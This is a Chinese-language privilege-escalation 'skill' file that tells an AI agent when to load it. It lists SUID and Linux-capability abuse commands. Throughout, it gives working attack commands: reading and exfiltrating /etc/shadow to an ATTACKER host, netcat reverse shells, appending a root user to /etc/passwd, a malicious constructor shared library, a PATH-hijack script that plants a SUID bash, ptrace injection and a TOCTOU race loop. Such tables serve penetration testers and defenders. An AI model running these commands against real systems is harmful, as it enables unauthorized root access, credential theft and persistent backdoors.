# SUID/SGID 与 Capabilities 利用技巧

> **AI 加载指令**：当你需要详细的 SUID 二进制文件利用命令（GTFOBins 前 30 名）、针对特定 capability 的滥用技术以及自定义 SUID 二进制文件利用方法论时加载本文件。假定已加载主 [SKILL.md](./SKILL.md) 以了解枚举和一般提权流程。

---

## 1. 前 30 个 SUID 二进制文件 — 利用命令

以下所有命令均假定该二进制文件设置了 SUID 位（`-rwsr-xr-x` 且属主为 root）。

### 1.1 Shell / 解释器

| # | 二进制文件 | 利用命令 | 说明 |
|---|---|---|---|
| 1 | `bash` | `bash -p` | `-p` 保留 effective UID |
| 2 | `sh` | `sh -p` | 与 bash 相同 |
| 3 | `dash` | `dash -p` | Debian 上常见 |
| 4 | `zsh` | `zsh` | 无需标志即可降为 root |
| 5 | `csh` | `csh` | 继承 SUID |
| 6 | `python` | `python -c 'import os; os.execl("/bin/sh","sh","-p")'` | 适用于 python2/3 |
| 7 | `perl` | `perl -e 'exec "/bin/sh";'` | — |
| 8 | `ruby` | `ruby -e 'exec "/bin/sh"'` | — |
| 9 | `lua` | `lua -e 'os.execute("/bin/sh")'` | — |
| 10 | `php` | `php -r 'pcntl_exec("/bin/sh", ["-p"]);'` | 需要 pcntl 扩展 |

### 1.2 文件读取器 / 编辑器

| # | 二进制文件 | 利用命令 | 说明 |
|---|---|---|---|
| 11 | `vim` / `vi` | `vim -c ':!/bin/sh'` | 或使用 `:set shell=/bin/sh` 然后 `:shell` |
| 12 | `nano` | `nano /etc/shadow` → 读取哈希 | 没有直接 shell；用于文件读写 |
| 13 | `less` | `less /etc/shadow` → `!/bin/sh` | 按 `!` 然后输入命令 |
| 14 | `more` | `more /etc/shadow` → `!/bin/sh` | 必须处于分页模式（小终端） |
| 15 | `ed` | `ed` → `!/bin/sh` | 行编辑器 |
| 16 | `man` | `man man` → `!/bin/sh` | 内部使用分页器（less） |
| 17 | `view` | `view -c ':!/bin/sh'` | 只读版 vim |

### 1.3 文件操作

| # | 二进制文件 | 利用命令 | 说明 |
|---|---|---|---|
| 18 | `cp` | `cp /etc/shadow /tmp/shadow` | 读取敏感文件；或覆盖 `/etc/passwd` |
| 19 | `mv` | 用构造的版本替换 `/etc/passwd` | 破坏性操作 — 先备份 |
| 20 | `cat` | `cat /etc/shadow` | 只读 — 离线破解哈希 |
| 21 | `tee` | `echo 'hacker:...:0:0::/root:/bin/bash' \| tee -a /etc/passwd` | 追加到文件 |
| 22 | `dd` | `dd if=/etc/shadow of=/tmp/shadow` | 原始文件复制 |

### 1.4 执行 / 实用工具

| # | 二进制文件 | 利用命令 | 说明 |
|---|---|---|---|
| 23 | `find` | `find . -exec /bin/sh -p \; -quit` | 经典 GTFOBins |
| 24 | `awk` | `awk 'BEGIN {system("/bin/sh -p")}'` | — |
| 25 | `env` | `env /bin/sh -p` | — |
| 26 | `nmap` | 旧版：`nmap --interactive` → `!sh`；新版：`nmap --script=<(echo 'os.execute("/bin/sh")')` | `--interactive` 在 5.21+ 中已移除 |
| 27 | `strace` | `strace -o /dev/null /bin/sh -p` | 跟踪 = 执行 |
| 28 | `ltrace` | `ltrace -b -L /bin/sh -p` | 相同概念 |
| 29 | `taskset` | `taskset 1 /bin/sh -p` | CPU 亲和性包装器 = 执行 |
| 30 | `time` | `time /bin/sh -p` | 计时包装器 |

### 1.5 带 SUID 的网络二进制文件

| 二进制文件 | 利用方式 | 说明 |
|---|---|---|
| `wget` | `wget --post-file=/etc/shadow http://ATTACKER/` | 外传；或 `wget -O /etc/cron.d/rev http://ATTACKER/cron` |
| `curl` | `curl file:///etc/shadow`；`curl -o /etc/cron.d/rev http://ATTACKER/cron` | 读/写文件 |
| `socat` | `socat stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane` | 完整的 TTY root shell |
| `nc` / `ncat` | 以 root 身份绑定/反弹 shell | `nc -e /bin/sh ATTACKER PORT` |

---

## 2. 针对特定 Capability 的利用

### 2.1 cap_setuid（最危险）

任何拥有该 capability 的二进制文件都可以将自身 UID 更改为 0。

```bash
# Python
/usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Perl
/usr/bin/perl = cap_setuid+ep
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# PHP
/usr/bin/php = cap_setuid+ep
php -r 'posix_setuid(0); system("/bin/bash");'

# Ruby
/usr/bin/ruby = cap_setuid+ep
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'

# Node.js
/usr/bin/node = cap_setuid+ep
node -e 'process.setuid(0); require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'
```

### 2.2 cap_dac_override（绕过文件权限）

可以无视所有权/权限读取或写入任意文件。

```bash
# If vim has cap_dac_override:
vim /etc/shadow          # Read and edit shadow file
vim /etc/passwd          # Add root-level user
vim /root/.ssh/authorized_keys   # Plant SSH key

# If python has cap_dac_override:
python3 -c '
f = open("/etc/shadow"); print(f.read())
'
# Or write:
python3 -c '
with open("/etc/passwd","a") as f:
    f.write("hacker:$1$xyz$hash:0:0::/root:/bin/bash\n")
'
```

### 2.3 cap_dac_read_search（读取任意文件）

```bash
# If tar has cap_dac_read_search:
tar czf /tmp/shadow.tar.gz /etc/shadow
tar xzf /tmp/shadow.tar.gz -C /tmp/

# If base64 has it:
base64 /etc/shadow | base64 -d
```

### 2.4 cap_sys_admin（挂载、BPF、命名空间）

```bash
# Mount host filesystem (in a container context)
mkdir /mnt/host
mount /dev/sda1 /mnt/host
# Full host access

# Abuse via unshare (create user namespace, remap UID)
unshare -r /bin/bash
# Now root inside the namespace
```

### 2.5 cap_sys_ptrace（进程注入）

```bash
# Inject into a root process
python3 << 'PYEOF'
import ctypes, sys

libc = ctypes.CDLL("libc.so.6")
PTRACE_ATTACH = 16
PTRACE_POKETEXT = 4
PTRACE_DETACH = 17

pid = int(sys.argv[1])  # PID of root process
libc.ptrace(PTRACE_ATTACH, pid, 0, 0)
# ... inject shellcode into process memory ...
PYEOF

# Simpler: use gdb if available
gdb -p <root_pid> -batch -ex 'call system("chmod +s /bin/bash")'
```

### 2.6 cap_net_raw（网络嗅探）

```bash
# If tcpdump has cap_net_raw:
tcpdump -i eth0 -w /tmp/capture.pcap -c 1000

# If python has cap_net_raw:
# Use scapy to sniff credentials
python3 -c '
from scapy.all import *
sniff(filter="tcp port 80", prn=lambda p: p.show(), count=50)
'
```

### 2.7 cap_fowner（更改文件所有权）

```bash
# Change ownership of /etc/shadow to current user
python3 -c 'import os; os.chown("/etc/shadow", 1000, 1000)'
# Now read/modify shadow as normal user
```

### 2.8 cap_chown（更改任意文件的所有权）

```bash
# Similar to cap_fowner — take ownership of sensitive files
chown $(id -u):$(id -g) /etc/shadow
```

---

## 3. 自定义 SUID 二进制文件利用

### 3.1 方法论

```
Custom SUID binary found?
│
├── 1. Identify the binary type
│   ├── file /path/to/binary          → ELF? script wrapper?
│   └── strings /path/to/binary       → find hardcoded paths, commands
│
├── 2. Analyze behavior
│   ├── strace /path/to/binary 2>&1   → syscalls (open, exec, access)
│   ├── ltrace /path/to/binary 2>&1   → library calls (system, popen)
│   └── Run with various inputs       → observe behavior
│
├── 3. Find injection vectors
│   ├── Calls system()/popen() with user input? → command injection
│   ├── Opens files from PATH? → PATH hijack
│   ├── Loads shared libs from writable dir? → lib hijack
│   ├── Reads config from writable location? → config poisoning
│   └── Uses relative paths for commands? → PATH hijack
│
└── 4. Exploit
    ├── PATH hijack: export PATH=/tmp:$PATH; create /tmp/<command>
    ├── Lib hijack: place evil .so in writable RPATH/RUNPATH
    ├── Command injection: inject shell metacharacters
    └── Race condition: TOCTOU on checked files
```

### 3.2 PATH 劫持示例

```bash
# Binary runs "service apache2 restart" (relative path)
strings /usr/local/bin/suid_binary | grep service

# Create malicious "service" in PATH
echo '#!/bin/bash' > /tmp/service
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >> /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH

# Execute the SUID binary
/usr/local/bin/suid_binary
# → /tmp/bash -p
```

### 3.3 通过 RPATH/RUNPATH 进行共享库劫持

```bash
# Check RPATH/RUNPATH
readelf -d /usr/local/bin/suid_binary | grep -i path
# RUNPATH: /home/user/lib

# Check what libraries it needs
ldd /usr/local/bin/suid_binary
# libcustom.so => not found

# Create malicious library
cat > /tmp/evil.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>
static void pwn() __attribute__((constructor));
void pwn() {
    setuid(0); setgid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC -o /home/user/lib/libcustom.so /tmp/evil.c

# Run the SUID binary → root shell
```

### 3.4 TOCTOU 竞态条件

```bash
# If SUID binary checks file permission then reads it:
# access("/tmp/userfile", R_OK) → open("/tmp/userfile")

# Race: swap file between check and open
while true; do
    ln -sf /home/user/allowed.txt /tmp/userfile
    ln -sf /etc/shadow /tmp/userfile
done &

# Repeatedly run the SUID binary
while true; do
    /usr/local/bin/suid_binary /tmp/userfile 2>/dev/null | grep root && break
done
```

---

## 4. 快速参考：Capabilities → 利用

| Capability | 攻击类型 | 影响 |
|---|---|---|
| `cap_setuid+ep` | 直接更改 UID | **Root shell** |
| `cap_setgid+ep` | 直接更改 GID | **Root 组** |
| `cap_dac_override+ep` | 读写任意文件 | **编辑 shadow/passwd** |
| `cap_dac_read_search+ep` | 读取任意文件 | **凭据 dump** |
| `cap_sys_admin+ep` | 挂载、BPF、命名空间 | **宿主机文件系统** |
| `cap_sys_ptrace+ep` | 进程注入 | **劫持 root 进程** |
| `cap_sys_module+ep` | 加载内核模块 | **内核 rootkit** |
| `cap_net_raw+ep` | 原始套接字 | **凭据嗅探** |
| `cap_fowner+ep` | 更改文件所有权 | **获取 shadow 所有权** |
| `cap_chown+ep` | 更改任意所有权 | **与 fowner 相同** |
| `cap_kill+ep` | 向任意进程发送信号 | **DoS / 竞态条件** |
| `cap_net_bind_service+ep` | 绑定 <1024 端口 | **服务仿冒** |
